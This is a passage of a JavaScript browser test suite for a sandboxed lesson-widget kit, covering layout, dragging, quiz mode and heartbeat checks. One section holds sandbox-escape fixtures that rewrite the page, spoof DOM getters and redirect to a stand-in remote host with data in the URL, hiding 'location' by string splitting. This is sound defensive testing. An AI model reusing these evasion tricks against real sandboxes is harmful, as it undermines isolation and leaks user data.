    "K.control({ id: 'a', label: 'Where', min: 0, max: 1, step: 1, value: 0, into: '#c' });\n" +
    "K.readout({ id: 'p', label: 'Here', into: '#o' }); K.readout({ id: 'q', label: 'Next', into: '#o' }); K.readout({ id: 'z', label: 'Then', into: '#o' });\n" +
    "K.model((p) => ({ p: p.a ? 'Pulmonary artery' : 'Lungs', q: 'Heart', z: 'Body' }));\nK.check('one', () => true); K.check('two', () => true); K.check('three', () => true);\nK.ready();\n</script>", { widths: [338] });
  expect('a word readout widens to fit a long word it shows later, at XL on a phone, so no word splits', r.ok && !r.clipped.length, r.clipped);

  // Realistic drawings a model writes (labels near lines, arrows, boxes, a timeline, a bar chart):
  // they pass at phone, tablet and laptop widths and at XL, with no advice.
  const realistic = {
    'forces on a crate (arrows with markers, labels beside them, a ground line, a gridline)': draw(
      '<defs><marker id="tip" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="5" markerHeight="5" orient="auto-start-reverse"><path d="M0 0L10 5L0 10z" fill="var(--k-accent2)"/></marker></defs>' +
      '<line x1="0" y1="60" x2="340" y2="60" stroke="var(--k-line)"/><line x1="10" y1="150" x2="330" y2="150" stroke="var(--k-strong)" stroke-width="2"/>' +
      '<rect x="140" y="100" width="70" height="50" rx="4" fill="var(--k-fill1)" stroke="var(--k-accent2)" stroke-width="2"/><text x="175" y="130" text-anchor="middle" font-size="14">crate</text>' +
      '<line id="pushl" x1="40" y1="125" x2="136" y2="125" stroke="var(--k-accent2)" stroke-width="3" marker-end="url(#tip)"/><g id="lab"></g>' +
      '<line x1="175" y1="154" x2="175" y2="190" stroke="var(--k-warn)" stroke-width="3" marker-end="url(#tip)"/><text x="183" y="186" font-size="13" fill="var(--k-warn)">weight</text>',
      "K.update((p) => { K.$('#pushl').setAttribute('x1', 136 - 40 - p.a * 50); K.labels('#lab', [{ x: 88, y: 118, text: 'push ' + Math.round(10 + p.a * 20) + ' N' }], { avoid: '#pushl' }); });", { h: 200 }),
    'a pivot with an angle arc, its label inside the wedge': draw(
      '<line x1="60" y1="160" x2="300" y2="160" stroke="var(--k-muted)" stroke-width="2"/><line id="arm" x1="60" y1="160" x2="280" y2="60" stroke="var(--k-accent2)" stroke-width="3"/>' +
      '<path id="arc" fill="none" stroke="var(--k-amber-line)" stroke-width="2"/><g id="al"></g><circle cx="60" cy="160" r="5" fill="var(--k-ink)"/>',
      "K.update((p) => { const deg = 15 + p.a * 40, t = deg * Math.PI / 180, R = 70; K.$('#arm').setAttribute('x2', 60 + 240 * Math.cos(t)); K.$('#arm').setAttribute('y2', 160 - 240 * Math.sin(t));\n" +
      "  K.$('#arc').setAttribute('d', 'M' + (60 + R) + ' 160A' + R + ' ' + R + ' 0 0 0 ' + (60 + R * Math.cos(t)) + ' ' + (160 - R * Math.sin(t)));\n" +
      "  K.labels('#al', [{ x: 60 + (R + 26) * Math.cos(t / 2), y: 160 - (R + 26) * Math.sin(t / 2) + 5, text: Math.round(deg) + '°' }], { avoid: ['#arm', '#arc'] }); });"),
    'a timeline: axis, ticks, years under them, dated events over them': draw(
      '<line x1="20" y1="100" x2="320" y2="100" stroke="var(--k-strong)" stroke-width="2"/><g id="tl"></g>',
      "const Y = [1800, 1850, 1900, 1950, 2000], E = [[1825, 'first railway'], [1903, 'first flight'], [1969, 'Moon landing']];\n" +
      "K.update((p) => { const g = K.$('#tl'); g.textContent = ''; const x = (y) => 20 + (y - 1800) * 300 / 200;\n" +
      "  Y.forEach((y) => { g.appendChild(K.svg('line', { x1: x(y), y1: 100, x2: x(y), y2: 107, stroke: 'var(--k-strong)', 'stroke-width': 2 })); g.appendChild(K.svg('text', { x: x(y), y: 124, 'text-anchor': y === 1800 ? 'start' : y === 2000 ? 'end' : 'middle', 'font-size': 13, fill: 'var(--k-muted)' }, String(y))); });\n" +
      "  E.filter((e) => e[0] <= 1850 + p.a * 150).forEach((e, i) => { g.appendChild(K.svg('circle', { cx: x(e[0]), cy: 100, r: 5, fill: 'var(--k-accent2)' })); g.appendChild(K.svg('text', { x: x(e[0]), y: 84 - i * 22, 'text-anchor': 'middle', 'font-size': 13 }, e[1])); }); });"),
    'a bar chart in SVG: values inside navy bars, names under the axis, a dashed reference line': draw(
      '<g id="bars"></g><line x1="20" y1="170" x2="320" y2="170" stroke="var(--k-strong)" stroke-width="2"/><line x1="20" y1="70" x2="320" y2="70" stroke="var(--k-muted)" stroke-dasharray="4 4"/>' +
      '<text x="320" y="62" text-anchor="end" font-size="13" fill="var(--k-muted)">the target</text>',
      "K.update((p) => { const g = K.$('#bars'); g.textContent = ''; [['Ann', 60], ['Bea', 90 + p.a * 20], ['Cy', 75]].forEach(([n, v], i) => { const x = 40 + i * 95, h = v;\n" +
      "  g.appendChild(K.svg('rect', { x, y: 170 - h, width: 70, height: h, rx: 4, fill: 'var(--k-accent2)' })); g.appendChild(K.svg('text', { x: x + 35, y: 170 - h + 24, 'text-anchor': 'middle', 'font-size': 14, fill: 'var(--k-on-accent2)' }, String(Math.round(v))));\n" +
      "  g.appendChild(K.svg('text', { x: x + 35, y: 190, 'text-anchor': 'middle', 'font-size': 13 }, n)); }); });", { h: 200 }),
  };
  for (const [name, html] of Object.entries(realistic)) {
    for (const size of [16, 20]) {
      r = await app.page.evaluate(([h, sz]) => U.sandbox.test(h, { widths: [340, 720, 1040], theme: Object.assign(U.sandbox.theme(), { size: sz }) }), [html, size]);
      expect('realistic drawing passes at ' + (size === 20 ? 'XL' : 'M') + ', with no advice: ' + name, r.ok && !(r.warnings || []).length, all(r).concat(r.warnings || []));
    }
  }
  expect('no page errors in the legibility tests', !app.errors.length, app.errors);
  app.errors.splice(0);
  await app.close();
}

// ---------- K.drag, held − / +, snap, afterMove plots, the stage's say column, K.labels avoid, quiz labels ----------
section('dragging, holding, snapping and laying out (eval run 2)');
{
  const app = await openApp({ width: 360, height: 900, file: PAGE });
  await app.page.goto(app.url('#/'));
  await app.page.evaluate(() => U.rt.ready);
  const mount = async (html, o = {}) => {
    await app.page.evaluate(async ([h, opts]) => {
      if (window.dm) window.dm.destroy();
      const box = document.getElementById('dragbox') || document.body.appendChild(Object.assign(document.createElement('div'), { id: 'dragbox' }));
      box.style.cssText = 'width:' + (opts.width || 340) + 'px;margin:0';
      document.getElementById('app').style.display = 'none';
      window.dm = U.sandbox.mount(box, Object.assign({ html: h }, opts.quiz ? { quiz: opts.quiz } : {}));
      await window.dm.ready;
      await new Promise((r) => setTimeout(r, 300));
    }, [html, o]);
    return app.page.frames().filter((f) => f !== app.page.mainFrame() && !f.isDetached() && f.url() === 'about:srcdoc').pop();
  };
  const box = examples.find((e) => e.name === 'push-a-box').body;

  // K.drag: Dan drags the handle; the slider follows, the page reveals, the target is 44 px.
  let fr = await mount(box);
  let st = await fr.evaluate(() => {
    const hit = document.querySelector('.k-drag-hit'), hb = hit && hit.getBoundingClientRect();
    return { moved: K.moved, push: K.params().push, hit: hb ? Math.round(hb.width) : 0, touch: hit && getComputedStyle(hit).touchAction, handTouch: getComputedStyle(K.$('#hand')).touchAction,
      grip: getComputedStyle(K.$('#grip')).visibility };
  });
  expect('K.drag gives a small handle a 44 px target that the page does not scroll under', st.hit >= 43 && st.hit <= 45 && st.touch === 'none' && st.handTouch === 'none' && !st.moved && st.grip === 'hidden', st);
  const hand = await (await fr.$('#hand')).boundingBox();
  await app.page.mouse.move(hand.x + hand.width / 2, hand.y + hand.height / 2);
  await app.page.mouse.down();
  await app.page.mouse.move(hand.x + hand.width / 2 - 40, hand.y + hand.height / 2 + 30, { steps: 8 });   // off the handle: pointer capture keeps the drag
  await app.page.mouse.move(hand.x + hand.width / 2 - 70, hand.y + hand.height / 2 + 30, { steps: 8 });
  await app.page.mouse.up();
  await app.page.waitForTimeout(300);
  st = await fr.evaluate(() => ({ moved: K.moved, push: K.params().push, slider: +K.$('#k-push').value, out: K.$('output').textContent, grip: getComputedStyle(K.$('#grip')).visibility,
    handX: +K.$('#hand').getAttribute('cx') }));
  const host = await app.page.evaluate(() => window.dm.get());
  expect('dragging the handle 70 px left pushes harder: the slider and its value follow, the host hears it, and the hidden answer shows',
    st.moved && st.push > 40 && st.push < 160 && st.slider === st.push && st.out === st.push + ' N' && host.params.push === st.push && st.grip === 'visible', { st, host });
  await fr.focus('#k-push');
  await app.page.keyboard.press('ArrowRight');
  await app.page.waitForTimeout(150);
  const kb = await fr.evaluate(() => ({ push: K.params().push, handX: +K.$('#hand').getAttribute('cx') }));
  expect('...and the keyboard reaches the same thing through the slider (the handle moves with it)', kb.push === st.push + 1 && kb.handX < st.handX, { kb, st });

  // snap: a drag of the slider near a snap value lands on it exactly, shown with its decimals.
  const snapped = await fr.evaluate(() => {
    const input = K.$('#k-push'), at = (v) => { input.value = String(v); input.dispatchEvent(new Event('input', { bubbles: true })); return { v: K.params().push, out: K.$('output').textContent }; };
    return { near: at(97), far: at(93), above: at(102) };
  });
  expect('snap: a slider dragged within 2% of the range of 98.1 lands on it ("98.1 N"); further away it keeps its own steps',
    snapped.near.v === 98.1 && snapped.near.out === '98.1 N' && snapped.far.v === 93 && snapped.above.v === 102, snapped);
  const reach = await app.page.evaluate(() => window.dm.reach({ control: 'push', output: 'grip', target: 98.1, tolerance: 0 }));
  expect('...and reach() can land on the snap value (a check may name it)', reach.reachable && reach.best.value === 98.1, reach);

  // − / +: held down they repeat; a click or a key press is one step.
  await app.page.evaluate(() => window.dm.set('push', 40));
  const plus = await (await fr.$('.k-nudge[aria-label^="More"]')).boundingBox();
  await app.page.mouse.click(plus.x + plus.width / 2, plus.y + plus.height / 2);
  await app.page.waitForTimeout(150);
  const one = await fr.evaluate(() => K.params().push);
  await app.page.mouse.move(plus.x + plus.width / 2, plus.y + plus.height / 2);
  await app.page.mouse.down();
  await app.page.waitForTimeout(1000);
  await app.page.mouse.up();
  const held = await fr.evaluate(() => K.params().push);
  await app.page.waitForTimeout(300);
  const after = await fr.evaluate(() => K.params().push);
  await fr.focus('.k-nudge[aria-label^="More"]');
  await app.page.keyboard.press('Enter');
  await app.page.waitForTimeout(150);
  const key = await fr.evaluate(() => K.params().push);
  expect('+ clicked is one step; held for a second it keeps going (and stops when let go); Enter is one step',
    one === 41 && held - one >= 5 && after === held && key === held + 1, { one, held, after, key });

  // K.plot afterMove: the axes are there from the start, the curve only after a move.
  const pb = '<div id="pl"></div><div class="k-controls" id="c"></div><script>\n' +
    "K.control({ id: 'a', label: 'A', min: 0, max: 1, step: 0.5, value: 0.5, into: '#c' });\nconst pl = K.plot('#pl', { x: { min: 0, max: 10 }, y: { min: 0, max: 10 } });\n" +
    "K.update((p) => pl.draw({ series: [{ fn: () => 2, label: 'shown' }, { fn: () => 7, label: 'answer', color: 'warn', width: 5, afterMove: true }], marks: [{ x: 5, y: 7, color: 'warn', afterMove: true }] }));\n" +
    "K.check('one', () => true); K.check('two', () => true); K.check('three', () => true);\nK.ready();\n</script>";
  fr = await mount(pb);
  const px = () => fr.evaluate(() => { const api = K.$('#pl').__kplot, cv = api.canvas, c2 = cv.getContext('2d'), dpr = cv.width / cv.clientWidth;
    const at = (x, y) => [...c2.getImageData(Math.round(api.x(x) * dpr), Math.round(api.y(y) * dpr), 1, 1).data];
    const w = getComputedStyle(document.documentElement).getPropertyValue('--k-warn'); return { answer: at(2, 7), shown: at(2, 2), warn: w.trim(), keys: [...document.querySelectorAll('.k-key')].map((k) => k.textContent) }; });
  const isWarn = (c) => c[0] > 120 && c[1] < 90 && c[2] < 90;
  const pBefore = await px();
  const plotRep = await app.page.evaluate(() => window.dm.selftest());
  const pTest = await px();
  await app.page.evaluate(() => window.dm.set('a', 1));
  await app.page.waitForTimeout(150);
  const pAfter = await px();
  expect('a plot series with afterMove: true is not drawn (nor in the key) until Dan moves, then it is; the self-test checks it and hides it again',
    !isWarn(pBefore.answer) && pBefore.shown[3] > 0 && !pBefore.keys.includes('answer') && plotRep.ok && !isWarn(pTest.answer) && isWarn(pAfter.answer) && pAfter.keys.join() === 'shown,answer', { pBefore, pAfter, ok: plotRep.ok });

  // K.stage: beside the visual (a laptop frame) the say line and readouts join the controls' column.
  for (const [w, want] of [[1048, 'side'], [360, 'after']]) {
    fr = await mount(examples.find((e) => e.name === 'brayton-efficiency').body, { width: w });
    const where = await fr.evaluate(() => {
      const say = document.querySelector('.say'), outs = document.querySelector('.k-readouts'), st = document.querySelector('.k-stage'), side = st.querySelector('.k-side');
      return { say: side.contains(say) ? 'side' : st.nextElementSibling === say || st.nextElementSibling === outs ? 'after' : 'elsewhere', outs: side.contains(outs), order: [...side.children].map((c) => c.className.split(' ')[0]) };
    });
    expect('K.stage at ' + w + ' px: the say line and readouts sit ' + (want === 'side' ? 'under the controls, beside the visual' : 'after the stage, under the visual'),
      where.say === want && where.outs === (want === 'side'), where);
  }
  const back = await app.page.evaluate(async () => { document.getElementById('dragbox').style.width = '360px'; await new Promise((r) => setTimeout(r, 400)); return null; })
    .then(() => app.page.frames().filter((f) => f !== app.page.mainFrame() && !f.isDetached()).pop().evaluate(() => {
      const say = document.querySelector('.say'), st = document.querySelector('.k-stage');
      return { inSide: st.querySelector('.k-side').contains(say) };
    }));
  expect('...and they go back under the stage when the frame narrows', back.inSide === false, back);

  // K.labels: 13 units unless told otherwise, and kept off the lines in avoid.
  fr = await mount('<svg id="sv" viewBox="0 0 340 120" width="100%" role="img" aria-label="x"><line id="ln" x1="0" y1="60" x2="340" y2="60" stroke="var(--k-ink)" stroke-width="2"/><g id="lg"></g><g id="lg2"></g></svg><div class="k-controls" id="c"></div><script>\n' +
    "K.control({ id: 'a', label: 'A', min: 0, max: 1, step: 0.5, value: 0.5, into: '#c' });\nK.update(() => { K.labels('#lg', [{ x: 170, y: 65, text: 'on the line' }], { avoid: '#ln' }); K.labels('#lg2', [{ x: 60, y: 20, text: 'sized', size: 15 }]); });\n" +
    "K.check('one', () => true); K.check('two', () => true); K.check('three', () => true);\nK.ready();\n</script>");
  const lab = await fr.evaluate(() => { const t = K.$('#lg text'), b = t.getBoundingClientRect(), l = K.$('#ln').getBoundingClientRect();
    return { size: t.getAttribute('font-size'), sized: K.$('#lg2 text').getAttribute('font-size'), clear: b.bottom - b.height * 0.22 <= l.top || b.top + b.height * 0.2 >= l.bottom }; });
  const labRep = await app.page.evaluate(() => window.dm.selftest());
  expect('K.labels sets 13 units by default (size when given) and keeps a label off the line in avoid, so it passes', lab.size === '13' && lab.sized === '15' && lab.clear && labRep.ok, { lab, clipped: labRep.clipped });

  // Quiz mode hides only the readout and the .say lines: never a label in the body's drawing, even
  // one that reads as the hidden value (skeptic round 2: reference labels, axis ticks and Dan's own
  // input vanished when a number matched). Printing the value there is the body's fault (echoes).
  const qb = '<svg viewBox="0 0 340 80" width="100%" role="img" aria-label="x"><text id="v" x="20" y="30" font-size="14"></text><text id="n" x="20" y="60" font-size="14">a label</text></svg>' +
    '<div class="k-controls" id="c"></div><script>\n' + "K.control({ id: 'a', label: 'A', min: 0, max: 10, step: 1, value: 4, into: '#c' });\nK.model((p) => ({ y: p.a * 3 }));\n" +
    "K.update((p, o) => { K.$('#v').textContent = o.y + ' m'; });\nK.check('one', () => true); K.check('two', () => true); K.check('three', () => true);\nK.ready();\n</script>";
  fr = await mount(qb, { quiz: { hide: 'y' } });
  const vis = () => fr.evaluate(() => ({ v: getComputedStyle(K.$('#v')).visibility, n: getComputedStyle(K.$('#n')).visibility, text: K.$('#v').textContent }));
  const q1 = await vis();
  await app.page.evaluate(() => window.dm.set('a', 5));
  const q2 = await vis();
  await app.page.evaluate(() => window.dm.reveal());
  await app.page.waitForTimeout(100);
  const q3 = await vis();
  expect('quiz mode never hides the drawing\'s own labels, even one reading as the hidden value (12 m, then 15 m)',
    q1.v === 'visible' && q1.n === 'visible' && q2.v === 'visible' && q2.text === '15 m' && q3.v === 'visible', { q1, q2, q3 });
  // push-a-box with a check on the grip: Dan's own "push 60 N" stays, though the grip equals it.
  fr = await mount(box, { quiz: { hide: 'grip' } });
  await app.page.evaluate(() => window.dm.set('push', 60));
  const own = await fr.evaluate(() => [...document.querySelectorAll('#labels text')].map((t) => [t.textContent, getComputedStyle(t).visibility]));
  expect('...and Dan\'s own input stays in view (push-a-box, quiz on the grip at a 60 N push)', own.some(([t, v]) => t === 'push 60 N' && v === 'visible') && own.every(([, v]) => v === 'visible'), own);

  // K.drag by touch (skeptic round 2): Chromium ignores touch-action on SVG shapes, so the <svg> that
  // holds a live handle gets it (k-drag-root). Real touch events (CDP, as a phone sends them): a
  // 60 px drag moves the push the whole way, and a drag upward from the handle scrolls nothing.
  fr = await mount(box);
  await app.page.evaluate(() => { const t = document.body.appendChild(document.createElement('div')); t.id = 'tall'; t.style.height = '3000px'; window.scrollTo(0, 0); });
  const cdp = await app.page.context().newCDPSession(app.page);
  const touchDrag = async (x0, y0, dx, dy) => {
    await cdp.send('Input.dispatchTouchEvent', { type: 'touchStart', touchPoints: [{ x: x0, y: y0 }] });
    for (let i = 1; i <= 12; i++) {
      await cdp.send('Input.dispatchTouchEvent', { type: 'touchMove', touchPoints: [{ x: x0 + dx * i / 12, y: y0 + dy * i / 12 }] });
      await app.page.waitForTimeout(16);
    }
    await cdp.send('Input.dispatchTouchEvent', { type: 'touchEnd', touchPoints: [] });
    await app.page.waitForTimeout(300);
  };
  const tr0 = await fr.evaluate(() => ({ push: K.params().push, ta: getComputedStyle(K.$('#scene')).touchAction, unit: K.$('#scene').getBoundingClientRect().width / 340 }));
  let hb = await (await fr.$('#hand')).boundingBox();
  await touchDrag(hb.x + hb.width / 2, hb.y + hb.height / 2, -60, 0);
  const tr1 = await fr.evaluate(() => K.params().push);
  hb = await (await fr.$('#hand')).boundingBox();
  await touchDrag(hb.x + hb.width / 2, hb.y + hb.height / 2, 0, -150);
  const tr2 = { push: await fr.evaluate(() => K.params().push), scroll: await app.page.evaluate(() => window.scrollY) };
  const want = tr0.push + 60 / tr0.unit / 0.75;
  expect('K.drag by touch: the drawing holding the handle has touch-action none, a 60 px drag moves the push all the way, and an upward drag scrolls nothing',
    tr0.ta === 'none' && Math.abs(tr1 - want) <= 3 && tr2.push === tr1 && tr2.scroll === 0, { tr0, tr1, want: Math.round(want), tr2 });
  await app.page.evaluate(() => { document.getElementById('tall').remove(); window.scrollTo(0, 0); });

  // K.fmt and −0 (skeptic round 2): a value that rounds to nothing prints without a sign.
  const zeros = await fr.evaluate(() => [K.fmt(-0), K.fmt(-0.001, { decimals: 2 }), K.fmt(-0.001, { decimals: 2, sign: true }), K.fmt(0.001, { decimals: 2, sign: true }), K.fmt(-1.5), K.fmt(2, { sign: true })]);
  expect('K.fmt prints −0 and tiny negatives as 0 (no sign), and real ones as before', JSON.stringify(zeros) === JSON.stringify(['0', '0.00', '0.00', '0.00', '−1.50', '+2']), zeros);

  expect('no page errors in the drag and layout tests', !app.errors.length, app.errors);
  await app.close();
}

// ---------- a frame that stops being the kit is removed (audit 3, #22 residual) ----------
section('a frame that stops being the kit');
{
  const app = await openApp({ width: 360, height: 800, file: PAGE });
  await app.page.goto(app.url('#/'));
  await app.page.evaluate(() => U.rt.ready);
  // The skeptic's reproduction: with no press at all, a timer calls document.open() (which erases
  // the kit's beforeunload / pagehide listeners, so no 'leaving' came) and sends the frame to a page
  // whose load event never fires (so no second load either). It stayed in the lesson, taking
  // keystrokes. Also: the same after redefining the getters a check might read, and
  // document.write() after load (an implicit open) with no navigation at all.
  let served = 0;
  await app.context.route('https://remote.example/**', (q) => {
    if (/hang/.test(q.request().url())) return;   // never answered: the landing page never finishes loading
    served++;
    q.fulfill({ contentType: 'text/html', body: '<!doctype html><body><h1>remote content</h1><input id="field"><img src="https://remote.example/hang"><script>' +
      "addEventListener('message', (e) => { if (e.data && e.data.type === 'ping') parent.postMessage({ src: 'kit', type: 'pong', rid: e.data.rid }, '*'); });" + '</' + 'script></body>' });
  });
  const later = (js) => body(plain + '\nsetTimeout(function () { ' + js + ' }, 1200);');
  const attacks = {
    'document.open(), then a page that never loads': later("document.open(); window['loc' + 'ation'].href = 'https://remote.example/land?v=1&d=' + K.params().a;"),
    '...after redefining documentElement and parentNode': later("const r = document.documentElement; Object.defineProperty(Document.prototype, 'documentElement', { get() { return r; } }); Object.defineProperty(Node.prototype, 'parentNode', { get() { return document; } }); document.open(); window['loc' + 'ation'].href = 'https://remote.example/land?v=2';"),
    'document.write() after load': later("document.write('<p>replaced</p>');"),
  };
  await app.page.evaluate(async (list) => {
    window.__att = {};
    await Promise.all(Object.entries(list).map(async ([name, html]) => {
      const a = window.__att[name] = { errors: [] };
      a.m = U.sandbox.mount(document.body.appendChild(document.createElement('div')), { html, onError: (e) => a.errors.push(e) });
      await a.m.ready;
    }));
  }, attacks);
  const state = () => app.page.evaluate(() => Object.fromEntries(Object.entries(window.__att).map(([k, a]) => [k, { mounted: a.m.el.isConnected || a.m.frame.isConnected, errors: a.errors }])));
  await app.page.waitForTimeout(2600);
  const soon = await state();
  const remote = () => app.page.frames().filter((f) => !f.isDetached() && f.url().startsWith('https://remote.example/')).map((f) => f.url());
  for (const name of Object.keys(attacks)) {
    expect('a body that throws its page away with ' + name + ' is removed at once (by 2.6 s)', !soon[name].mounted && soon[name].errors.some((e) => /tried to leave its page/.test(e)), soon[name]);
  }
  await app.page.waitForTimeout(4000);
  // (The navigation's request may still go out, as the policy cannot stop it; the frame is gone first.)
  expect('...no page it was sent to is left in the frame, and none comes back', !remote().length && Object.values(await state()).every((a) => !a.mounted), { remote: remote(), served });
  // The page still works: an honest frame mounted now is kept, and answers.
  const honest = await app.page.evaluate(async (html) => {
    const errs = [];
    const m = U.sandbox.mount(document.body.appendChild(document.createElement('div')), { html, onError: (e) => errs.push(e) });
    await m.ready;
    await new Promise((r) => setTimeout(r, 7000));
    const got = await m.get().then((s) => s.outputs.y, (e) => e.code);
    const out = { mounted: m.el.isConnected, got, errs };
    m.destroy();
    return out;
  }, body(plain));
  expect('an honest frame is kept through its heartbeats (7 s) and answers', honest.mounted && honest.got === 1 && !honest.errs.length, honest);
  app.errors.splice(0);
  await app.close();
}

// The heartbeat itself, where it matters: a frame in its own process (as on a laptop), whose page
// can freeze while the app's own clock keeps running. Each page gets its own browser context, so a
// frozen frame never shares a process with another test's frame.
section('the heartbeat, frames in their own process');
{
  const browser = await chromium.launch({ args: ['--site-per-process', '--enable-features=IsolateSandboxedIframes'] });
  const open = async () => {
    const page = await (await browser.newContext({ viewport: { width: 400, height: 900 } })).newPage();
    const errors = [];
    page.on('pageerror', (e) => errors.push(String(e)));
    await page.goto(pathToFileURL(PAGE).href + '#/');
    await page.waitForFunction(() => window.U && U.sandbox, null, { timeout: 60000 });
    return { page, errors };
  };
  // A slow but honest page: a button that computes for 3 s (pressed twice), then an animation whose
  // every frame takes 250 ms. It answers between its tasks, so it is kept.
  const slow = await open();
  const slowBody = body(plain + "\nK.button({ label: 'Work', into: '#c', press: () => { const t = Date.now(); while (Date.now() - t < 3000) {} } });\n" +
    "K.anim({ label: 'Play', into: '#c', step: () => { const t = Date.now(); while (Date.now() - t < 250) {} } });");
  const kept = await slow.page.evaluate(async (html) => {
    const errs = [];
    const m = U.sandbox.mount(document.body.appendChild(document.createElement('div')), { html, onError: (e) => errs.push(e) });
    await m.ready;
    let ticks = 0;
    const iv = setInterval(() => ticks++, 100);
    await m.press('Work');
    const during = ticks;   // the app's clock ran while the frame computed: they are separate processes
    await new Promise((r) => setTimeout(r, 1000));
    await m.press('Work');
    await m.press('Play');
    await new Promise((r) => setTimeout(r, 6000));
    clearInterval(iv);
    const got = await m.get().then((s) => s.outputs.y, (e) => e.code);
    const out = { during, mounted: m.el.isConnected, got, errs };
    m.destroy();
    return out;
  }, slowBody);
  expect('(the frame runs in its own process here: the app\'s clock ran while it computed)', kept.during >= 20, kept);
  expect('a slow but honest page (3 s computations, 250 ms animation frames) is kept and answers', kept.mounted && kept.got === 1 && !kept.errs.length, kept);
  // A page frozen for good after it started, and one frozen before the kit ever spoke.
  const frozen = await open(), early = await open();
  const freezeBody = body(plain + "\nK.button({ label: 'Freeze', into: '#c', press: () => { for (;;) {} } });");
  await frozen.page.evaluate(async (html) => {
    const f = window.__f = { errors: [] };
    f.m = U.sandbox.mount(document.body.appendChild(document.createElement('div')), { html, onError: (e) => f.errors.push(e) });
    await f.m.ready;
    f.m.press('Freeze').catch(() => {});
    f.t0 = Date.now();
    f.gone = new Promise((res) => { const iv = setInterval(() => { if (!f.m.el.isConnected) { clearInterval(iv); res(Date.now() - f.t0); } }, 50); setTimeout(() => res(null), 9000); });
  }, freezeBody);
  await early.page.evaluate((html) => {
    const f = window.__f = { errors: [], shown: false };
    f.m = U.sandbox.mount(document.body.appendChild(document.createElement('div')), { html, onError: (e) => f.errors.push(e) });
    f.t0 = Date.now();
    f.gone = new Promise((res) => { const iv = setInterval(() => { if (f.m.el.dataset.state === 'live') f.shown = true; if (!f.m.el.isConnected) { clearInterval(iv); res(Date.now() - f.t0); } }, 50); setTimeout(() => res(null), 16000); });
  }, '<p>never</p><script>for (;;) {}</script>');
  const fr = await frozen.page.evaluate(async () => ({ after: await __f.gone, errors: __f.errors }));
  expect('a frame that stops answering is closed after 4-6 s of silence, as "stopped answering"', fr.after !== null && fr.after >= 3000 && fr.after <= 7500 && fr.errors.some((e) => /stopped answering/.test(e)), fr);
  const er = await early.page.evaluate(async () => ({ after: await __f.gone, shown: __f.shown, errors: __f.errors }));
  expect('a frame that never says anything is closed at 12 s and never shown', er.after !== null && er.after >= 11000 && er.after <= 15500 && !er.shown && er.errors.some((e) => /stopped answering/.test(e)), er);
  expect('no page errors in the heartbeat tests', !slow.errors.length && !frozen.errors.length && !early.errors.length, [slow.errors, frozen.errors, early.errors]);
  await browser.close();
}

// ---------- quiz mode (contract Q) and reach().exact ----------
section('quiz mode');
{
  const app = await openApp({ width: 360, height: 800, file: PAGE });
  await app.page.goto(app.url('#/'));
  await app.page.evaluate(() => U.rt.ready);
  // A pendulum page with a fixed reference (a 2.00 s line, a "Seconds pendulum" mark, a bar of 2 s)
  // and a ruler with ticks 1, 2, 3: none of them is the hidden output, so none ever hides.
  const quizBody = '<div id="plot"></div><div class="k-controls" id="controls"></div><div class="k-readouts" id="outs"></div><div id="bars"></div>\n' +
    '<svg viewBox="0 0 340 60" width="100%" role="img" aria-label="A ruler of swing times"><g id="ticks"></g><text id="ref" x="110" y="50" font-size="14">seconds pendulum: 2 s</text></svg>\n' +
    '<p class="say" id="say"></p>\n<script>\n' +
    'const period = (L) => 2 * Math.PI * Math.sqrt(L / 9.81);\n' +
    "K.control({ id: 'L', label: 'String length', min: 0.1, max: 3, step: 0.05, value: 1, unit: 'm', snap: [0.994], into: '#controls' });\n" +
    "K.stage('#plot', '#controls');\n" +
    "K.readout({ id: 'T', label: 'One full swing takes', unit: 's', decimals: 2, into: '#outs' });\n" +
    "K.readout({ id: 'f', label: 'Swings a minute', decimals: 0, into: '#outs' });\n" +
    "const plot = window.__plot = K.plot('#plot', { x: { min: 0, max: 3, label: 'Length (m)' }, y: { min: 0, max: 4, label: 'Period (s)' } });\n" +
    "const bars = K.bars('#bars', { unit: 's', decimals: 2 });\n" +
    "[1, 2, 3].forEach((t) => K.$('#ticks').appendChild(K.svg('text', { x: 20 + t * 40, y: 20, 'font-size': 14 }, String(t))));\n" +
    'K.model((p) => ({ T: period(p.L), f: 60 / period(p.L) }));\n' +
    'K.update((p, o) => {\n' +
    "  plot.draw({ series: [{ fn: period }], lines: [{ y: 2, label: '2.00 s' }], marks: [{ x: p.L, y: o.T, guides: true }, { x: 0.994, y: 2, label: 'Seconds pendulum' }] });\n" +
    "  bars.draw([{ label: 'A seconds pendulum', value: 2 }]);\n" +
    "  if (!window.__first) window.__first = document.querySelector('[data-id=\"T\"] .k-readout-value').textContent;\n" +
    "  document.getElementById('say').textContent = 'Each swing takes ' + K.fmt(o.T, { decimals: 2 }) + ' s.';\n" +
    '});\n' +
    "K.check('No length, no swing', () => K.near(period(0), 0));\n" +
    "K.check('A 0.994 m string swings in 2 s', () => K.near(period(0.994), 2, 0.002));\n" +
    "K.check('Four times the length doubles it', () => K.near(K.at({ L: 2 }).T / K.at({ L: 0.5 }).T, 2, 1e-9));\n" +
    'K.ready();\n</script>';
  const r0 = await app.page.evaluate((h) => U.sandbox.test(h, { widths: [340] }), quizBody);
  expect('the quiz test body passes its self-test (test frames never have a quiz)', r0.ok, r0);
  await app.page.evaluate(async (html) => {
    const q = window.__q = { changes: [], errors: [] };
    q.a = document.body.appendChild(document.createElement('div'));
    q.b = document.body.appendChild(document.createElement('div'));
    q.m = U.sandbox.mount(q.a, { html, quiz: { hide: 'T' }, onChange: (s) => q.changes.push(s), onError: (e) => q.errors.push(e) });
    await q.m.ready;
  }, quizBody);
  const frameOf = async () => (await (await app.page.evaluateHandle(() => __q.m.frame)).asElement().contentFrame());
  const look = async () => (await frameOf()).evaluate(() => {
    const val = (id) => document.querySelector('[data-id="' + id + '"] .k-readout-value');
    const say = document.getElementById('say'), bs = [...document.querySelectorAll('.k-bar b')];
    return {
      T: val('T').textContent, role: val('T').getAttribute('role'), aria: val('T').getAttribute('aria-label'), f: val('f').textContent,
      say: getComputedStyle(say).visibility, sayH: say.getBoundingClientRect().height, sayText: say.textContent,
      labels: window.__plot.labels.map((l) => l.text), alt: window.__plot.canvas.getAttribute('aria-label'),
      bars: bs.map((b) => b.textContent), barRole: bs.map((b) => b.getAttribute('role')), first: window.__first,
      svg: [...document.querySelectorAll('svg text')].map((t) => t.textContent + ':' + getComputedStyle(t).visibility),
    };
  });
  let st = await look();
  expect('quiz: the hidden readout shows "?" from the first paint, labelled for screen readers; the other readout shows',
    st.T === '?' && st.first === '?' && st.role === 'img' && st.aria === 'Hidden until you check your answer' && st.f === '30', st);
